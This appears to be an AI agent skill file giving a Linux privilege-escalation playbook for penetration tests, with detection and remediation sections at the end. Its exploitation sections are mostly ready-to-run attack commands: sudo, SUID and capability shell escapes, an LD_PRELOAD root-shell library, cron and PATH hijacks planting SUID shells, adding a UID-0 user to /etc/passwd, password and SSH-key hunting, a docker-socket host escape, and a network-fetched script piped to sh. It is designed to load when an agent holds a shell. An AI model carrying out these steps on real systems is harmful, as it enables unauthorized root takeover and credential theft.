---
name: godmode-linux-privesc
description: "Linux/Unix local privilege escalation for authorized engagements: enumerate and exploit SUID/SGID binaries, file capabilities, sudo misconfigurations (GTFOBins), writable cron jobs and systemd units, PATH hijacking, weak service/socket permissions, NFS no_root_squash, readable shadow/backups, and kernel exploits (PwnKit CVE-2021-4034, DirtyPipe CVE-2022-0847, Looney Tunables CVE-2023-4911, GameOver(lay) CVE-2023-2640/32629, nf_tables CVE-2024-1086) plus container-to-host escapes. Covers automated enumeration (linpeas, pspy, LinEnum) and manual triage. Load when you have a low-priv shell on Linux and need root, or are triaging a suspected local-privesc path."
version: "1.2.0"
last_verified: "2026-12-25"
category: privesc
surface: "Linux / Unix host (local privilege escalation)"
severity: critical
difficulty: intermediate
triggers:
  - "linux privilege escalation"
  - "privesc"
  - "suid"
  - "gtfobins"
  - "sudo -l"
  - "root from shell"
  - "linpeas"
  - "dirtypipe"
  - "pwnkit"
  - "capabilities privesc"
  - "writable cron"
  - "kernel exploit linux"
tags:
  - privesc
  - linux
  - post-exploitation
  - local
  - kernel
mitre:
  - T1548.001
  - T1548.003
  - T1068
  - T1053.003
  - T1574.007
  - T1611
  - T1543.002
cwe:
  - CWE-250
  - CWE-269
  - CWE-732
  - CWE-426
  - CWE-250
owasp:
  - "A01:2021"
capec:
  - CAPEC-233
  - CAPEC-69
tools:
  - linpeas
  - pspy
  - LinEnum
  - gtfobins
  - linux-exploit-suggester
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-windows-privesc
  - godmode-credential-access
  - godmode-persistence
  - godmode-lateral-movement
authorization: required
sources:
  - title: "GTFOBins"
    url: "https://gtfobins.github.io/"
    kind: tool
  - title: "HackTricks — Linux Privilege Escalation"
    url: "https://book.hacktricks.xyz/linux-hardening/privilege-escalation"
    kind: research
  - title: "PayloadsAllTheThings — Linux Privilege Escalation"
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Linux%20-%20Privilege%20Escalation.md"
    kind: research
  - title: "PEASS-ng (linpeas)"
    url: "https://github.com/peass-ng/PEASS-ng"
    kind: tool
  - title: "pspy — unprivileged process snooping"
    url: "https://github.com/DominicBreuker/pspy"
    kind: tool
  - title: "Qualys — PwnKit: LPE in polkit's pkexec (CVE-2021-4034)"
    url: "https://blog.qualys.com/vulnerabilities-threat-research/2022/01/25/pwnkit-local-privilege-escalation-vulnerability-discovered-in-polkits-pkexec-cve-2021-4034"
    date: "2022-01"
    kind: advisory
  - title: "Max Kellermann — The Dirty Pipe Vulnerability (CVE-2022-0847)"
    url: "https://dirtypipe.cm4all.com/"
    date: "2022-03"
    kind: research
  - title: "Qualys — Looney Tunables (CVE-2023-4911) advisory"
    url: "https://www.qualys.com/2023/10/03/cve-2023-4911/looney-tunables-local-privilege-escalation-glibc-ld-so.txt"
    date: "2023-10"
    kind: advisory
  - title: "Wiz — Ubuntu OverlayFS GameOver(lay) (CVE-2023-2640 / CVE-2023-32629)"
    url: "https://www.wiz.io/blog/ubuntu-overlayfs-vulnerability"
    date: "2023-07"
    kind: research
  - title: "NVD — CVE-2024-1086 (nf_tables use-after-free LPE)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2024-1086"
    date: "2024-01"
    kind: cve
  - title: "Notselwyn — Flipping Pages: exploiting CVE-2024-1086"
    url: "https://pwning.tech/nftables/"
    date: "2024-03"
    kind: research
  - title: "Qualys — Baron Samedit sudo heap overflow (CVE-2021-3156)"
    url: "https://blog.qualys.com/vulnerabilities-threat-research/2021/01/26/cve-2021-3156-heap-based-buffer-overflow-in-sudo-baron-samedit"
    date: "2021-01"
    kind: advisory
  - title: "MITRE ATT&CK — Abuse Elevation Control Mechanism: Setuid and Setgid (T1548.001)"
    url: "https://attack.mitre.org/techniques/T1548/001/"
    kind: standard
---

# Linux Local Privilege Escalation — Offensive Methodology

A low-privilege shell on Linux is rarely the end state. Root almost always exists one misconfiguration away: a SUID binary that shells out, a sudo rule with a GTFOBins entry, a world-writable cron script, a capability on a interpreter, or an unpatched kernel. This skill is a decision tree from `id` to `uid=0`, prioritizing quiet, config-based wins (which survive patched kernels and leave little forensic trail) over loud kernel exploits (which can panic production boxes).

> **Authorization:** Kernel exploits can crash hosts and corrupt data; `DirtyPipe`-class writes modify files on disk. Only run these against systems in a written, authorized scope. Prefer config-based escalation and safe PoCs on production; save kernel exploits for lab/approved windows. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Orient:** `id`, `sudo -l`, `uname -a`, `hostname`, `cat /etc/os-release`, `cat /proc/version`. Know who you are, what you can sudo, and the exact kernel/distro before touching exploits.
2. **Enumerate fast:** run `linpeas` (or manual one-liners if you must stay quiet). Triage its red/yellow highlights.
3. **Walk the config ladder** (quiet → loud): sudo rules → SUID/SGID → capabilities → cron/systemd/timers → writable services/sockets → PATH → NFS → readable secrets.
4. **Watch what runs:** `pspy` to catch root cron/processes without being root.
5. **Only then kernel:** match `uname -r` + distro to a verified CVE; confirm the exploit targets the exact version; run in an approved window.
6. **Prove impact** (`id` as root, read a planted canary), stabilize, then write up with remediation (`godmode-reporting`).

---

## Reconnaissance & Surface Mapping

### Automated enumeration

```bash
# linpeas — the standard. Pipe from memory to avoid touching disk where possible.
curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh
# quieter / targeted modes
./linpeas.sh -o system_information,procs_crons_timers_srvcs_sockets,software_information,interesting_files  # select sections
# alternatives when linpeas is flagged
./LinEnum.sh -t ; ./lse.sh -l1
# kernel CVE matcher (treat output as hints, verify before running anything)
./linux-exploit-suggester.sh
```

### Manual one-liners (quiet, no dropped binary)

```bash
sudo -l 2>/dev/null                              # sudo rules (most common quick win)
find / -perm -4000 -type f 2>/dev/null           # SUID
find / -perm -2000 -type f 2>/dev/null           # SGID
getcap -r / 2>/dev/null                           # file capabilities
cat /etc/crontab; ls -la /etc/cron.* /etc/cron.d/ # cron
find / -writable -type d 2>/dev/null | grep -vE '^/proc|^/sys'   # writable dirs
find / -writable ! -user $(whoami) -type f 2>/dev/null           # writable files you don't own
ls -la /etc/passwd /etc/shadow                   # readable/writable auth files?
cat /etc/exports 2>/dev/null                      # NFS shares (no_root_squash)
mount; cat /proc/mounts                           # mount opts (nosuid? nodev?)
env; cat ~/.bashrc ~/.profile                    # env / PATH clues, stored creds
```

### Watch root activity without root

```bash
# pspy sees processes (and cron) spawned by any user, including short-lived root jobs
./pspy64 -pf -i 1000    # print cmdline + file events, poll 1s
```

`pspy` is how you find the writable script a root cron runs every minute — the single most reliable non-kernel path.

---

## Detection & Triage (decision tree)

```
sudo -l shows a rule?            → GTFOBins the binary (sudo section). Often instant root.
SUID binary not in coreutils?    → GTFOBins (suid section); check custom binaries with strings/ltrace.
getcap shows cap_setuid/dac?     → capabilities abuse (python/perl/openssl).
pspy shows root running a script
   you can write?                → inject into it (cron/systemd).
writable /etc/passwd?            → add a root user with a known hash.
NFS no_root_squash + you're root
   on an NFS client?             → plant a SUID root binary on the share.
none of the above?               → match uname -r + distro to a verified kernel CVE.
```

Always exhaust config-based paths first: they work on fully patched kernels, are quiet, and won't panic a box.

---

## Exploitation

### 1. Sudo misconfiguration (GTFOBins) — the first thing to check

```bash
sudo -l
# (ALL) NOPASSWD: /usr/bin/find   → root shell:
sudo find . -exec /bin/sh \; -quit
# common GTFOBins sudo escapes:
sudo vim -c ':!/bin/sh'                 # editors
sudo awk 'BEGIN{system("/bin/sh")}'
sudo less /etc/profile    # then: !/bin/sh
sudo env /bin/sh ; sudo python3 -c 'import os;os.system("/bin/sh")'
sudo nmap --interactive  # legacy; --script for newer
```

**LD_PRELOAD / LD_LIBRARY_PATH with `env_keep`:** if `sudo -l` shows `env_keep+=LD_PRELOAD`:

```c
// shell.c  —  gcc -fPIC -shared -o /tmp/x.so shell.c -nostartfiles
#include <stdlib.h>
void _init(){ setuid(0); setgid(0); system("/bin/bash -p"); }
```
```bash
sudo LD_PRELOAD=/tmp/x.so <any-allowed-binary>
```

**sudo version CVEs** — check `sudo --version`:
- **CVE-2021-3156 (Baron Samedit):** heap overflow, exploitable with *no* sudo rule needed, sudo < 1.9.5p2. Test: `sudoedit -s '\' $(perl -e 'print "A" x 1000')` → a `malloc(): ... corrupted` / segfault indicates vulnerable.
- **CVE-2019-14287:** `sudo -u#-1 <cmd>` runs as root when the rule allows `(ALL, !root)`.
- **CVE-2023-22809 (sudoedit):** `EDITOR='vim -- /etc/passwd'` edits arbitrary files when a `sudoedit` rule exists, sudo 1.8.0–1.9.12p1.

### 2. SUID / SGID binaries

```bash
find / -perm -4000 -type f 2>/dev/null
# Any non-standard SUID binary → GTFOBins "suid":
# e.g. SUID find / cp / nmap / vim / python:
./find . -exec /bin/sh -p \; -quit    # -p keeps euid
# SUID bash on old systems:
/path/bash -p
```

For custom SUID binaries: `strings ./bin`, `ltrace ./bin`, look for `system()`/`popen()` calls on relative paths (→ PATH hijack) or calls to other binaries (→ hijack the callee).

### 3. File capabilities

```bash
getcap -r / 2>/dev/null
# cap_setuid on python → root:
/usr/bin/python3 -c 'import os;os.setuid(0);os.system("/bin/sh")'
# cap_setuid on perl:
perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/sh";'
# cap_dac_read_search / cap_dac_override → read/write any file (e.g. /etc/shadow)
```

### 4. Writable cron / systemd / timers

```bash
# A root cron running a world-writable script:
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> /path/writable_script.sh
# wait for the job, then:
/tmp/rootbash -p
# PATH-relative cron command + writable PATH dir → drop a malicious binary of that name.
# Writable systemd unit / timer (root-run) → point ExecStart at your payload, then wait/trigger.
systemctl list-timers --all ; find /etc/systemd /lib/systemd -writable 2>/dev/null
```

### 5. Writable service binaries & sockets

Writable binary referenced by a root service, or a writable `.service` file: replace/modify, then restart (if you can) or wait for reboot. Writable Docker socket (`/var/run/docker.sock`) is effectively root — see container escapes below.

### 6. PATH hijacking

When a root-run program calls a binary by a relative name (e.g. `service`, `ps`) and you control an earlier PATH entry:

```bash
cd /tmp; echo '#!/bin/sh' > ps; echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' >> ps
chmod +x ps; export PATH=/tmp:$PATH
# trigger the root program that calls `ps`
```

### 7. NFS no_root_squash

```bash
cat /etc/exports    # look for: /share *(rw,no_root_squash)
# On a box where you ARE root (or another client), mount and plant a SUID bin:
mount -t nfs TARGET:/share /mnt
cp /bin/bash /mnt/rootbash; chmod +s /mnt/rootbash
# back on the target as low-priv:
/share/rootbash -p
```

### 8. Readable secrets & /etc/passwd write

```bash
# writable /etc/passwd → add a root-uid user:
openssl passwd -1 -salt x pass123    # → hash
echo 'pwn:$1$x$<hash>:0:0::/root:/bin/bash' >> /etc/passwd ; su pwn
# hunt for creds: history files, .ssh keys, *.conf, backups, /var/backups, env of other procs
grep -riE 'password|passwd|secret|api_key|token' /etc /opt /home 2>/dev/null
cat /var/backups/* 2>/dev/null ; find / -name 'id_rsa' 2>/dev/null
```

---

## Command Arsenal

The curated commands above cover the common path. The **full, copy-paste arsenal** — quiet orientation one-liners, every SUID/sudo/capability/cron/PATH/NFS/writable-service primitive with its GTFOBins escape, credential hunting, and the config-first vs kernel-exploit decision set — is in [`arsenal.md`](arsenal.md) in this skill folder. Load it when you need the full set for a specific primitive. Always prefer a config/misconfig path over a kernel exploit on production hosts, and verify every kernel CVE against the distro security tracker before firing.

---

## Kernel Exploits (verified — confirm version first)

**Match `uname -r` + distro to the exact affected range before running anything.** Kernel exploits can panic hosts; run only in approved windows. These are current and widely used.

### PwnKit — CVE-2021-4034 (polkit `pkexec`)

Memory-corruption in the SUID `pkexec`; exploitable in default configs, no auth needed. Present since 2009. Check: `ls -l /usr/bin/pkexec` (SUID) and package version.

```bash
pkexec --version    # polkit < 0.120 patched builds vary by distro — verify vendor advisory
# PoC family (GitHub: ly4k/PwnKit single-binary, berdav/CVE-2021-4034). Mitigation: chmod 0755 /usr/bin/pkexec.
```

### DirtyPipe — CVE-2022-0847

Pipe page-cache flaw lets an unprivileged user overwrite data in **read-only** files (introduced kernel 5.8; fixed 5.16.11/5.15.25/5.10.102). Two exploitation styles: overwrite `/etc/passwd` (root's `x` → empty, set uid 0), or inject into a SUID binary's `.text` to hijack it. Works on immutable/read-only-mounted files per Kellermann's write-up.

```bash
uname -r    # 5.8 <= ver < 5.16.11/5.15.25/5.10.102  → candidate
# PoC: Arinerron/dirtypipe or AlexisAhmed builds. Prefer the SUID-hijack variant to avoid corrupting /etc/passwd.
```

### Looney Tunables — CVE-2023-4911 (glibc `ld.so`)

Buffer overflow in `ld.so` parsing `GLIBC_TUNABLES`; root on default installs. Introduced glibc 2.34 (April 2021). Affects Fedora 37/38, Ubuntu 22.04/23.04, Debian 12/13 among others — verify glibc version.

```bash
ldd --version    # glibc >= 2.34 and unpatched → candidate
env -i /usr/bin/su --help 2>&1 | head  # Qualys PoC probes GLIBC_TUNABLES handling
```

### GameOver(lay) — CVE-2023-2640 / CVE-2023-32629 (Ubuntu OverlayFS)

Ubuntu-specific OverlayFS permission-check flaws; a user namespace + overlay mount sets file capabilities that survive to the real filesystem → root. **Ubuntu only** (not upstream). Fixed 2023-07-24.

```bash
# Ubuntu kernels: 6.2.0 (23.04), 5.19.0/5.15.0 (22.04), etc — confirm against ubuntu.com/security.
# Classic one-liner style PoC uses unshare + overlay mount to set cap_setuid on a copied shell.
unshare -rm sh -c "..."   # see Wiz write-up for the exact mount/setcap sequence
```

### nf_tables — CVE-2024-1086

Use-after-free → double-free in netfilter `nf_tables` (`nft_verdict_init` accepts a positive value as drop error). Affects kernels 3.15 → 6.8; in CISA KEV. Requires unprivileged user namespaces (`kernel.unprivileged_userns_clone=1`) in most PoCs. Notselwyn's "Flipping Pages" is the reference exploit against Debian/Ubuntu.

```bash
sysctl kernel.unprivileged_userns_clone   # =1 widens applicability
uname -r    # < 6.8 and unpatched → candidate
```

---

## Container-as-Host / Escapes

```bash
# Am I in a container? and privileged?
cat /proc/1/cgroup; ls -la /.dockerenv 2>/dev/null
capsh --print            # CAP_SYS_ADMIN present → likely privileged container
# Writable docker socket inside container = root on host:
docker -H unix:///var/run/docker.sock run -v /:/host -it alpine chroot /host sh
# Privileged container → mount host disk / abuse release_agent (cgroup v1):
# (release_agent escape and /dev access only work when --privileged or CAP_SYS_ADMIN)
```

Deeper container tradecraft (runC CVE-2019-5736, CVE-2022-0492 cgroups, Dirty COW in containers) lives in the container category; here, treat a writable docker/containerd socket or `--privileged` as a direct host-root primitive.

---

## Current Techniques & Recent CVEs

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2024-01 | **nf_tables UAF (CVE-2024-1086)** | Linux 3.15–6.8, userns enabled | Double-free, CISA KEV; Notselwyn "Flipping Pages" reference exploit |
| 2023-10 | **Looney Tunables (CVE-2023-4911)** | glibc ≥ 2.34 default installs | `GLIBC_TUNABLES` overflow in `ld.so`; Qualys |
| 2023-07 | **GameOver(lay) (CVE-2023-2640/32629)** | Ubuntu only (OverlayFS) | userns+overlay sets caps that persist; Wiz |
| 2022-03 | **DirtyPipe (CVE-2022-0847)** | kernel 5.8–5.16.11/5.15.25/5.10.102 | Overwrite read-only files / SUID `.text`; Kellermann |
| 2022-01 | **PwnKit (CVE-2021-4034)** | polkit `pkexec` default | No auth; mitigate `chmod 0755 pkexec`; Qualys |
| 2023-01 | **sudoedit (CVE-2023-22809)** | sudo 1.8.0–1.9.12p1 | `EDITOR=` extra `--` edits arbitrary files |
| 2021-01 | **Baron Samedit (CVE-2021-3156)** | sudo < 1.9.5p2 | Heap overflow, no rule needed; Qualys |
| ongoing | **GTFOBins** sudo/SUID/capability escapes | any misconfig | the config-based backbone; always check first |

Verify every CVE's affected range against the vendor advisory (Ubuntu/Debian/Red Hat security trackers) before exploiting — distros backport fixes, so a "vulnerable" `uname` can be patched.

---

## Proving Impact (Safe PoC)

- Demonstrate root with `id` (`uid=0`) and read a **non-sensitive** root-only file or a planted canary — not customer data.
- For `DirtyPipe`, prefer the SUID-hijack variant and **restore** the modified binary; avoid corrupting `/etc/passwd` on production.
- Screenshot the pre/post `id`, the exploit command, and a timestamp. Note the exact exploit/CVE used so the blue team can scope.
- Do **not** leave SUID root shells (`/tmp/rootbash`) behind — remove artifacts and record them in the report.

---

## Detection / Defender View

- **auditd / Sysmon-for-Linux:** `execve` of `pkexec`, `unshare`, `sudoedit`, `gcc` in `/tmp`, or SUID binaries with unusual args; `setuid`/`setgid` syscalls from non-root processes; `chmod` adding the SUID bit (`chmod u+s`). Watch `GLIBC_TUNABLES` in process env (Looney Tunables).
- **File integrity (AIDE/Tripwire/Falco):** new or modified SUID/SGID binaries, writes to `/etc/passwd`/`/etc/shadow`/`/etc/sudoers`, changes to cron/systemd units, new files in cron dirs.
- **Falco rules:** "Read sensitive file untrusted", "Launch privileged container", "Change thread namespace" (unshare/setns), "Write below /etc", "Non-sudo setuid".
- **Process lineage:** root shell whose parent is a web/db/service account; short-lived root cron children spawning shells (what `pspy` abuses — the defender's telemetry is the same journald/auditd events).
- **Kernel-exploit signals:** `unprivileged_userns_clone`/namespace creation bursts, `nf_tables` ops from unusual processes, kernel oops/panics in `dmesg`, segfaults in `pkexec`/`ld.so`/`sudo`.
- **Hunt:** unexpected members of `sudo`/`wheel`, new UID-0 accounts, SUID binaries outside a golden baseline, world-writable files in root-owned dirs.

## Remediation

- **Patch kernel and userspace promptly** (polkit, glibc, sudo, kernel); subscribe to the distro security tracker. Many of the above are config-independent and only a patch fixes them.
- **Minimize SUID/SGID:** audit with `find / -perm -4000`, remove the bit where not required, mount data filesystems `nosuid,nodev`.
- **Harden sudo:** least-privilege rules, no `NOPASSWD` on shell-capable binaries, avoid `env_keep` for `LD_*`, `Defaults use_pty`, `Defaults requiretty` where appropriate.
- **Restrict user namespaces** where unneeded: `kernel.unprivileged_userns_clone=0` / `user.max_user_namespaces=0` — kills a large class of kernel-exploit and overlay privescs.
- **File capabilities:** audit `getcap -r /`, remove `cap_setuid`/`cap_dac_*` from interpreters.
- **Cron/systemd hygiene:** no world-writable scripts/units run as root; absolute paths in cron; validate `PATH` in service files.
- **NFS:** never export with `no_root_squash`; use `root_squash` + `nosuid`.
- **Harden pkexec/polkit** if patching lags: `chmod 0755 /usr/bin/pkexec`.
- **Detect:** deploy auditd/Falco with the rules above and FIM on SUID + auth files.

## Engagement Cheatsheet

```bash
# 0. orient
id; sudo -l; uname -a; cat /etc/os-release
# 1. automated
curl -L .../linpeas.sh | sh ; ./pspy64 -pf -i 1000 &
# 2. config ladder (quiet wins)
sudo -l                                   # → GTFOBins
find / -perm -4000 -type f 2>/dev/null    # → GTFOBins suid
getcap -r / 2>/dev/null                   # → cap_setuid interpreters
ls -la /etc/cron* ; systemctl list-timers # → writable root jobs
cat /etc/exports                          # → no_root_squash
# 3. kernel (verify version, approved window only)
ldd --version; uname -r                   # → PwnKit/DirtyPipe/Looney/nf_tables/GameOverlay
# 4. prove: id (uid=0), read canary, clean up artifacts
```

## Pitfalls & OPSEC

- **Verify before you fire.** A `uname` in a CVE's range may be backport-patched; a wrong kernel exploit panics the host and burns the engagement. Prefer config paths on production.
- **GTFOBins drops a root shell but logs an execve** — fine for an authorized test, noisy for stealth. Use `-p` / `/bin/sh -p` so euid sticks.
- **Clean up:** remove `/tmp` payloads, SUID root shells, added users, and restore any file `DirtyPipe` modified. Record everything you changed.
- **Time-based false positives:** linux-exploit-suggester output is a hint, not truth — confirm the primitive manually.
- **Shared/ephemeral hosts (containers, CI):** root in a container ≠ host root unless you have a real escape primitive (privileged, CAP_SYS_ADMIN, writable socket). Don't over-claim impact.
- **Userns-dependent exploits** silently fail where `unprivileged_userns_clone=0` — check first rather than assuming the target is patched.

## Key References

- CWE-250 (unnecessary privileges), CWE-269 (improper privilege mgmt), CWE-732 (incorrect permissions), CWE-426 (untrusted search path); ATT&CK T1548.001, T1548.003, T1068, T1053.003, T1574.007, T1611.
- GTFOBins — https://gtfobins.github.io/
- HackTricks — Linux Privilege Escalation — https://book.hacktricks.xyz/linux-hardening/privilege-escalation
- PayloadsAllTheThings — Linux Privilege Escalation — https://github.com/swisskyrepo/PayloadsAllTheThings
- PEASS-ng (linpeas) — https://github.com/peass-ng/PEASS-ng ; pspy — https://github.com/DominicBreuker/pspy
- Qualys — PwnKit (CVE-2021-4034) — https://blog.qualys.com/vulnerabilities-threat-research/2022/01/25/pwnkit-local-privilege-escalation-vulnerability-discovered-in-polkits-pkexec-cve-2021-4034
- Max Kellermann — Dirty Pipe (CVE-2022-0847) — https://dirtypipe.cm4all.com/
- Qualys — Looney Tunables (CVE-2023-4911) — https://www.qualys.com/2023/10/03/cve-2023-4911/looney-tunables-local-privilege-escalation-glibc-ld-so.txt
- Wiz — GameOver(lay) (CVE-2023-2640/32629) — https://www.wiz.io/blog/ubuntu-overlayfs-vulnerability
- NVD CVE-2024-1086 — https://nvd.nist.gov/vuln/detail/CVE-2024-1086 ; Notselwyn — https://pwning.tech/nftables/
- Qualys — Baron Samedit (CVE-2021-3156) — https://blog.qualys.com/vulnerabilities-threat-research/2021/01/26/cve-2021-3156-heap-based-buffer-overflow-in-sudo-baron-samedit
